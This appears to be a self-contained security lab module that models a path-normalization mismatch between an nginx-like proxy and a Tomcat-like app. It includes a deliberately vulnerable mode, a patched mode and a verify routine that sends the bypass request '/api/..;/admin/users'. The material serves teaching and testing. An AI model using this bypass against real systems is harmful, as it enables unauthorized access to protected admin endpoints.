// Reference lab: an nginx-like edge blocks /admin by its OWN normalized path, then forwards
// the ORIGINAL request path; a Tomcat-like app strips ;path-parameters before resolving dot
// segments. Vulnerable: /api/..;/admin/users is not /admin at the edge but is at the app.
// Patched: the edge normalizes the way the app does (strips ;params) before its rule.
import { client, forward, json, serve } from './_kit.mjs';

export const meta = { playbook: 'proxy-app-path-normalization' };

const decode = (seg) => {
  try {
    return decodeURIComponent(seg);
  } catch {
    return seg;
  }
};
/** Resolve "." and ".." segments. */
function resolveDots(segs) {
  const out = [];
  for (const s of segs) {
    if (s === '.') continue;
    if (s === '..') out.pop();
    else out.push(s);
  }
  return out;
}
/** nginx-like: decode, merge slashes, resolve dots; ";" is an ordinary character. */
const edgePath = (raw) => '/' + resolveDots(raw.split('?')[0].split('/').filter(Boolean).map(decode)).join('/');
/** Tomcat-like: strip ;params from every segment, decode, then resolve dots. */
const appPath = (raw) => '/' + resolveDots(raw.split('?')[0].split('/').slice(1).map((s) => decode(s.split(';')[0])).filter((s, i, a) => s !== '' || i === a.length - 1)).join('/');

const NGINX_403 = '<html>\r\n<head><title>403 Forbidden</title></head>\r\n<body>\r\n<center><h1>403 Forbidden</h1></center>\r\n<hr><center>nginx</center>\r\n</body>\r\n</html>\r\n';

export async function start({ patched }) {
  // the app trusts the edge for /admin (no check of its own): a common split of duties
  const app = await serve((req, res) => {
    const path = appPath(req.url);
    if (path === '/api' || path === '/api/') return json(res, 200, { routes: ['GET /api/status', 'GET /admin/users (staff network only)'] });
    if (path === '/api/status') return json(res, 200, { ok: true });
    if (path === '/admin/users') return json(res, 200, { users: ['root', 'ADMIN-USERS-MARKER'] });
    return json(res, 404, { error: 'Not Found', path });
  });
  const edge = await serve(async (req, res, _url, raw) => {
    const checked = patched ? appPath(req.url) : edgePath(req.url);
    if (checked === '/admin' || checked.startsWith('/admin/')) {
      res.writeHead(403, { server: 'nginx', 'content-type': 'text/html' });
      return res.end(NGINX_403);
    }
    const up = await forward(app.url, { method: req.method, path: req.url, headers: { ...req.headers, 'x-forwarded-for': req.socket.remoteAddress }, body: raw });
    res.writeHead(up.status, { ...up.headers, server: 'nginx' });
    res.end(up.body);
  });
  return { url: edge.url, close: async () => (await edge.close(), await app.close()) };
}

export async function verify(base) {
  const http = client(base);
  const nf = await http('GET', '/grimoire-404-probe');
  const direct = await http('GET', '/admin/users');
  const merged = await http('GET', '//admin/users');
  const dots = await http('GET', '/api/../admin/users');
  const hit = await http('GET', '/api/..;/admin/users');
  return {
    control: direct.status === 403 && merged.status === 403 && dots.status === 403 && /nginx/.test(direct.text),
    controlEvidence: `404 from the app (${nf.json ? 'JSON' : 'other'}), /admin/users ${direct.status} nginx page, //admin ${merged.status}, /api/../admin ${dots.status}`,
    ok: hit.status === 200 && hit.text.includes('ADMIN-USERS-MARKER'),
    evidence: `/api/..;/admin/users → ${hit.status}`,
    steps: ['fingerprint-layers', 'map-edge-blocks', 'normalization-variants', 'verify'],
  };
}
